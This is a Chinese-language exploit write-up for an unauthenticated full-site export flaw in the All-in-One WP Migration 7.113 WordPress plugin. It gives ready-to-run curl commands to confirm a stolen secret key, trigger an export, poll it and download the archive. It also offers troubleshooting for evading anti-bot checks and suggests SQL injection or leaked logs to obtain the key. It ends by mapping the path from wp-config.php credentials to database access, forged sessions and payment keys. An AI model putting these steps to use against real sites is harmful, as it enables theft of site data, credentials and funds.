# All-in-One WP Migration 7.113 未授权整站导出

## 结论

插件把导出入口注册成 `wp_ajax_nopriv_ai1wm_export`，导出控制器只做一件事：
`ai1wm_verify_secret_key($secret_key)` —— 与 `wp_options.ai1wm_secret_key` 比对。
**没有 `current_user_can()`，没有 `check_ajax_referer()` / nonce。**
拿到 secret_key 即等价于拿到"整站打包"权限。

## 源码依据（7.113）

```
lib/controller/class-ai1wm-main-controller.php:1346
    add_action('wp_ajax_nopriv_ai1wm_export', array($this, 'ai1wm_export'));

lib/controller/class-ai1wm-export-controller.php
    ai1wm_export()  →  ai1wm_verify_secret_key($secret_key)   ← 唯一门槛

lib/model/class-ai1wm-file-htaccess.php  backups()
    # 只写：
    #   AddType application/octet-stream .wpress
    #   Options -Indexes
    # 没有 Require all denied → 归档文件可直接下载
```

## 前置条件

1. 目标站点启用 All-in-One WP Migration 7.113（指纹：`/wp-content/plugins/all-in-one-wp-migration/`，
   或 admin-ajax 上 `action=ai1wm_*` 返回非 `0`）。
2. 已知 `wp_options.ai1wm_secret_key`。获取路径（由易到难）：
   - 同站 SQL 注入读 `wp_options`（本例即由此取得）；
   - 配置/备份/日志泄露（`error_log`、`debug.log`、`.env`、旧备份包）；
   - 数据库只读权限（任意低权 DB 命中 wp_options）。
3. 若站点前置 JS 反机器人挑战（cookie 与出口 IP 绑定），必须用真实浏览器在同一 page 上下文发请求，
   换 IP / 纯 curl 会掉 cookie。

## 复现

```bash
HOST=<目标域名>
KEY=<ai1wm_secret_key>

# ① 定性：status 端点匿名可读（等价于"这个 key 是对的"）
curl -sk "https://$HOST/wp-admin/admin-ajax.php?action=ai1wm_status&secret_key=$KEY"
#   → 200 application/json
#     []  或  {"type":"info","message":"Preparing to export..."}

# ② 匿名触发导出（5 = Init）
curl -sk -X POST "https://$HOST/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "action=ai1wm_export&secret_key=$KEY&priority=5&ai1wm_manual_export=1"
#   → 200
#   {"action":"ai1wm_export","secret_key":"...","priority":10,"ai1wm_manual_export":"1",
#    "archive":"<domain>-<YYYYMMDD>-<HHMMSS>-<rand>.wpress","storage":"<id>"}
#   回显里出现 archive 名 = 服务端已创建归档任务与文件句柄

# ③ 轮询推进（不带 ai1wm_manual_export 时服务端 loopback 链自行往后跑）
while :; do
  curl -sk "https://$HOST/wp-admin/admin-ajax.php?action=ai1wm_status&secret_key=$KEY"; echo
  sleep 3
done
#   → "Preparing to export..." → "Checking for compatibility..." → ... → "Done. Export completed."

# ④ 取归档（archive 名来自 ②）
curl -sk -o site.wpress \
  "https://$HOST/wp-content/ai1wm-backups/<archive>"
```

## 判据

| 步骤 | 成立判据 |
|---|---|
| ① | HTTP 200 + `application/json` + 返回导出状态结构（不是 "-1" / "0"） |
| ② | HTTP 200 且 body 含 `archive` 字段的 `.wpress` 文件名 + `storage` id |
| ③ | message 从 `Preparing to export...` 继续向后推进（只停在 Preparing 说明 loopback 被断） |
| ④ | 200 + `application/octet-stream` + 体积与站点相当（几 MB ~ 数 GB） |

归档解包后：`wp-config.php` → `DB_NAME/DB_USER/DB_PASSWORD`、`AUTH_KEY/SALT`、
支付/商户密钥插件配置、`wp_users` 里的哈希。

## 常见失败原因

- `secret_key` 被轮换：② 返回 200 但 body 无 `archive`，或直接空 JSON；
  重新从 wp_options 取最新值。
- 插件未激活：admin-ajax 对未注册 action 回 `400` / `0`。
- 只跑到 `Preparing to export...` 不再推进：服务端无法 loopback 到自己（出站被封 / Host 头不对 /
  强制 HTTPS 证书不匹配），手动按 priority 递进 POST `priority=10,11,...` 逐个推进。
- 导出成功但下载 403/404：backups 目录被加固（`Require all denied`）或文件名带随机串猜不中
  —— 必须用 ② 回显的 archive 名，不要猜。
- 反机器人挑战：cookie 与出口 IP 绑定，换代理即失效；用浏览器上下文发 XHR。
- 大站导出耗时长（GB 级）：按分钟级轮询，注意单次请求超时。

## 危害链

未授权导出 → `.wpress` 匿名下载 → `wp-config.php`（DB 凭据、盐、第三方密钥）
→ 数据库直连 / 会话伪造 / 支付密钥 → 资金面。
